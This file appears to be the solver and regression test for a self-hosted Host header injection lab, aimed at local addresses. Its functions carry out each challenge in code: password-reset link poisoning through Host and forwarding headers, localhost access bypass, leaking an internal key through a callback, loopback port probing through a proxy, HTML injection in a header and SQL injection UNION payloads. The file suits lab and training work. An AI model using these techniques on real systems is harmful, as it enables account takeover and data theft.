#!/usr/bin/env python3
"""Solves every challenge of the Host header lab the intended way, over HTTP only.

    python3 labs/host-header/tests/solve.py               # all eleven
    python3 labs/host-header/tests/solve.py port parked   # only these

Nobody's browser is needed: the lab's mail gateway opens the links in the messages it carries.
It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import os
import re
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "host-header"
APP = os.environ.get("HOST_HEADER_APP_URL", "http://127.0.0.1:8500")
EXPLOIT = os.environ.get("HOST_HEADER_EXPLOIT_URL", "http://localhost:8501")
EDGE = os.environ.get("HOST_HEADER_EDGE_URL", "http://127.0.0.1:8502")
URLS = [APP, EXPLOIT, EDGE]

MINE = urllib.parse.urlsplit(EXPLOIT).netloc          # the name of my server: localhost:8501
HOME = urllib.parse.urlsplit(APP).netloc              # the name the lab is opened by: 127.0.0.1:8500
PASSWORD = "Tuesday-2026x"
JSON = {"Accept": "application/json"}
server = Client(EXPLOIT)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def hits():
    return server.get("/_/state.json").json()["hits"]


def arrives(pattern, seconds=20):
    """Waits for a request on my server whose address matches, and returns (match, request)."""
    deadline = time.monotonic() + seconds
    while time.monotonic() < deadline:
        for hit in hits():
            found = re.search(pattern, urllib.parse.unquote(hit["uri"]))
            if found:
                return found, hit
        time.sleep(0.5)
    raise AssertionError("nothing matching %s arrived at my server" % pattern)


def takeover(portal, username, headers, site=None):
    """Asks for a new password in somebody's name with the given headers, catches the link and uses it."""
    server.post("/_/clear", headers=JSON)
    browser = Client(APP)
    base = dict(site or {})
    reply = browser.post("/%s/forgot" % portal, {"username": username}, headers={**base, **headers})
    need(reply.status == 200 and "on its way" in reply.text, "%s would not send a message: %d" % (portal, reply.status))
    token = arrives(r"/%s/reset\?token=([0-9a-f]{32})" % portal)[0].group(1)
    # the link was written for my server. The token in it is good on the real one
    reply = browser.post("/%s/reset" % portal, {"token": token, "password": PASSWORD}, headers=base)
    need("Password changed" in reply.text, "%s did not take the new password" % portal)
    reply = browser.post("/%s" % portal, {"username": username, "password": PASSWORD}, headers=base)
    return one_flag(reply.text, "the account of %s" % username)


# 1 ---------------------------------------------------------------------------------------
def vhost():
    """One address, many names. The server is asked for names nobody linked to, and one of them answers."""
    visitor = Client(APP)
    usual = visitor.get("/", headers={"Host": "zqx-not-a-site.gantry.test"})
    need(usual.status == 404, "an invented name should not be a site")
    answers = {}
    for name in ("www", "mail", "dev", "test", "staging", "beta", "admin", "shop", "old", "portal"):
        reply = visitor.get("/", headers={"Host": name + ".gantry.test"})
        if reply.status != 404:
            answers[name] = reply
    need("staging" in answers, "no hidden name answered: %s" % sorted(answers))
    return one_flag(answers["staging"].text, "the staging site")


# 2 ---------------------------------------------------------------------------------------
def local():
    """The control room is for the console, and it knows the console by the name it is asked for."""
    visitor = Client(APP)
    reply = visitor.get("/control")
    need(reply.status == 403 and "console" in reply.text, "the control room should refuse an outsider")
    return one_flag(visitor.get("/control", headers={"Host": "localhost"}).text, "the control room")


# 3 ---------------------------------------------------------------------------------------
def reset():
    """The panel writes the link in the message with the name it was asked for. It is asked for mine."""
    return takeover("panel", "marta", {"Host": MINE})


# 4 ---------------------------------------------------------------------------------------
def forwarded():
    """Billing only answers to its own names, and then believes the proxy's header over them."""
    reply = Client(APP).post("/billing/forgot", {"username": "ansel"}, headers={"Host": MINE})
    need(reply.status == 400, "billing should not answer to an invented name: %d" % reply.status)
    return takeover("billing", "ansel", {"X-Forwarded-Host": MINE})


# 5 ---------------------------------------------------------------------------------------
def tenant():
    """An owner's pass says 'owner'. Which site it owns is taken from the name in the request."""
    owner = Client(APP)
    name = "solver%05x" % (int(time.time() * 1000) & 0xFFFFF)
    need(name in owner.post("/builder", {"name": name}).text, "the site builder did not make a site")
    own = owner.get("/owner", headers={"Host": name + ".gantry.test"})
    need(own.status == 200 and "Your notes are empty" in own.text, "the owner's page of my own site should open")
    return one_flag(owner.get("/owner", headers={"Host": "quince.gantry.test"}).text, "the owner's page of the bakery")


# 6 ---------------------------------------------------------------------------------------
def callback():
    """The health check calls 'itself' at whatever name the request carried, and takes its key along."""
    server.post("/_/clear", headers=JSON)
    visitor = Client(APP)
    need(visitor.get("/internal/keys").status == 403, "the internal pages should want a key")
    visitor.post("/uptime", {}, headers={"Host": MINE})
    key = arrives(r"^/internal/ping$")[1]["headers"].get("X-Gantry-Key", "")
    need(key.startswith("gk_"), "the health check did not bring its key: %r" % key)
    return one_flag(visitor.get("/internal/keys", headers={"X-Gantry-Key": key}).text, "the internal keys")


# 7 ---------------------------------------------------------------------------------------
def override():
    """X-Forwarded-Host was taken out of the desk. The standard header that says the same was not."""
    server.post("/_/clear", headers=JSON)
    reply = Client(APP).post("/desk/forgot", {"username": "petra"}, headers={"X-Forwarded-Host": MINE})
    need(reply.status == 200 and not hits(), "the desk should not believe X-Forwarded-Host any more")
    return takeover("desk", "petra", {"Forwarded": "for=203.0.113.9;host=%s;proto=http" % MINE})


# 8 ---------------------------------------------------------------------------------------
def routing():
    """The edge connects to whatever the Host header names. It is named a port of the machine itself."""
    edge = Client(EDGE)
    need("Quince Bakery" in edge.get("/", headers={"Host": "quince.gantry.test"}).text, "the edge should reach a hosted site")
    answers = {}
    for port in range(8500, 8521):
        reply = edge.get("/", headers={"Host": "127.0.0.1:%d" % port})
        if reply.status not in (502, 508):
            answers[port] = reply
    inside = [port for port, reply in answers.items() if "back office" in reply.text]
    need(inside, "nothing unusual answered on the loopback ports: %s" % sorted(answers))
    return one_flag(answers[inside[0]].text, "the back office")


# 9 ---------------------------------------------------------------------------------------
def port():
    """Webmail checks the name and lets anything follow the colon. A tag is opened there and never closed."""
    server.post("/_/clear", headers=JSON)
    me = Client(APP)
    name = "solver%05x" % (int(time.time() * 1000) & 0xFFFFF)
    me.post("/webmail/join", {"username": name, "password": PASSWORD})
    me.post("/webmail/forgot", {"username": name})
    source = me.get("/webmail/mailbox").text
    need("Your new password" in source and "&lt;a href=&quot;" in source, "my own message should show how the mail is written")
    # the link is in double quotes: close it, and open one of mine in single quotes that swallows what follows
    reply = Client(APP).post("/webmail/forgot", {"username": "orla"},
                             headers={"X-Forwarded-Host": "127.0.0.1:\"><a href='//%s/c?" % MINE})
    need(reply.status == 200, "webmail refused the request: %d" % reply.status)
    password = arrives(r"Your new password: <b>([0-9a-f]{18})</b>")[0].group(1)
    return one_flag(Client(APP).post("/webmail", {"username": "orla", "password": password}).text, "the mailbox of orla")


# 10 --------------------------------------------------------------------------------------
def parked():
    """The name asked for goes into a query as it comes. Apache stops a quote in Host; nobody stops the other header."""
    visitor = Client(APP)
    ask = lambda name: visitor.get("/", headers={"X-Forwarded-Host": name})  # noqa: E731
    need("Elderflower" in ask("elderflower.test").text, "a parked domain should show its page")
    need(ask("zqx'").status == 500 and ask("zqx''").status == 200, "one quote should break the page and two should not")
    tables = ask("zqx' UNION SELECT group_concat(name, ' '), 'tables' FROM sqlite_master WHERE type = 'table'-- ").text
    need("transfers" in tables, "the register's tables did not come out")
    columns = ask("zqx' UNION SELECT sql, 'columns' FROM sqlite_master WHERE name = 'transfers'-- ").text
    need("auth_code" in columns, "the columns of transfers did not come out")
    return one_flag(ask("zqx' UNION SELECT domain, auth_code FROM transfers WHERE domain LIKE 'millroad%'-- ").text, "the register")


# 11 --------------------------------------------------------------------------------------
def intranet():
    """A hidden name, a network that is taken on trust, and a link whose fixed name is turned into a user name."""
    site = {"Host": "intranet.gantry.test"}
    visitor = Client(APP)
    need(visitor.get("/", headers=site).status == 403, "the intranet should refuse an address outside the office")
    site["X-Forwarded-For"] = "10.20.0.77"
    front = visitor.get("/", headers=site)
    need(front.status == 200 and "<code>ops</code>" in front.text, "the intranet should open for the office network")
    # http://intranet.gantry.test + my prefix: after an @, what stood before is a user name
    return takeover("staff", "ops", {"X-Forwarded-Prefix": "@" + MINE}, site)


CHALLENGES = [
    ("vhost", vhost), ("local", local), ("reset", reset), ("forwarded", forwarded), ("tenant", tenant),
    ("callback", callback), ("override", override), ("routing", routing), ("port", port), ("parked", parked),
    ("intranet", intranet),
]


def isolation():
    """What must not work: every door opens only with its own key."""
    problems = []
    visitor = Client(APP)

    def check(condition, message):
        if not condition:
            problems.append(message)

    home = visitor.get("/")
    check(not FLAG_RE.search(home.text + visitor.get("/about").text), "a flag is on a public page")
    for name in ("localhost:8500", "127.0.0.1", "localhost.gantry.test", "console"):
        check(visitor.get("/control", headers={"Host": name}).status in (403, 404), "the control room opens as %s" % name)
    check(visitor.get("/control", headers={"X-Forwarded-Host": "localhost"}).status == 403, "the control room believes X-Forwarded-Host")
    check(visitor.get("/owner", headers={"Host": "quince.gantry.test"}).status == 403, "an owner's page opens without a pass")
    for key in ("", "gk_0000000000000000000000000000"):
        check(visitor.get("/internal/keys", headers={"X-Gantry-Key": key}).status == 403, "the internal keys open with the key %r" % key)
    for portal in ("panel", "billing", "desk"):
        check(visitor.post("/%s/reset" % portal, {"token": "0" * 32, "password": PASSWORD}).status == 404, "%s takes a made-up token" % portal)
        check(visitor.get("/%s/mailbox" % portal).url.endswith("/" + portal), "the mailbox of %s opens without an account" % portal)

    # each portal believes one thing only
    server.post("/_/clear", headers=JSON)
    attempts = [
        ("billing", "ansel", {"Forwarded": "host=" + MINE}),
        ("billing", "ansel", {"X-Forwarded-Prefix": "@" + MINE}),
        ("desk", "petra", {"X-Forwarded-Host": MINE}),
        ("desk", "petra", {"X-Host": MINE}),
        ("webmail", "iver", {"X-Forwarded-Host": MINE}),
        ("webmail", "iver", {"X-Forwarded-Host": "www.gantry.test.%s" % MINE}),
        ("webmail", "iver", {"Forwarded": "host=" + MINE}),
        ("panel", "emil", {"X-Forwarded-Host": MINE}),
        ("panel", "emil", {"Forwarded": "host=" + MINE}),
    ]
    for portal, username, headers in attempts:
        visitor.post("/%s/forgot" % portal, {"username": username}, headers=headers)
    seen = [hit["uri"] for hit in hits()]
    check(not seen, "a portal sent its mail to my server when it should not: %s" % seen[:3])

    office = {"Host": "intranet.gantry.test", "X-Forwarded-For": "10.20.0.77"}
    for headers in ({"Host": "intranet.gantry.test"}, {"Host": "intranet.gantry.test", "X-Forwarded-For": "10.21.0.7"},
                    {"Host": "intranet.gantry.test", "X-Forwarded-For": "110.20.0.7"}):
        check(visitor.get("/staff", headers=headers).status == 403, "the intranet opens for %s" % headers.get("X-Forwarded-For", "anybody"))
    check(visitor.get("/staff/join", headers=office).status == 404, "anybody can open a staff account")
    server.post("/_/clear", headers=JSON)
    for headers in ({"X-Forwarded-Host": MINE}, {"Forwarded": "host=" + MINE}):
        visitor.post("/staff/forgot", {"username": "kasper"}, headers={**office, **headers})
    check(not [hit for hit in hits() if "/staff/reset" in hit["uri"]], "the staff portal believes a host header")

    # the edge reaches the machine, the web server does not; and the back office is not published
    check("back office" not in visitor.get("/", headers={"Host": "127.0.0.1:8509"}).text, "the web server forwards to the back office")
    edge = Client(EDGE)
    check(edge.get("/staff", headers={"Host": "intranet.gantry.test"}).status == 403, "the edge is on the office network")
    check(edge.get("/control", headers={"Host": "localhost"}).status != 200 or not FLAG_RE.search(edge.get("/control", headers={"Host": "localhost"}).text),
          "the edge opens the control room")
    check(edge.get("/", headers={"Host": "127.0.0.2:8502"}).status == 508, "the edge calls itself")

    # the register is a file of its own: nothing else can be read through it
    leak = visitor.get("/", headers={"X-Forwarded-Host": "zqx' UNION SELECT group_concat(name, ' '), 'x' FROM sqlite_master-- "}).text
    check("accounts" not in leak and "tenants" not in leak, "the parking register reaches the site's own tables")
    check(visitor.get("/", headers={"Host": "elderflower.test"}).status == 200, "a parked domain does not answer by Host")
    check(visitor.get("/panel", headers={"X-Forwarded-Host": "zqx'"}).status == 200, "the register is read on pages that are not a front page")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
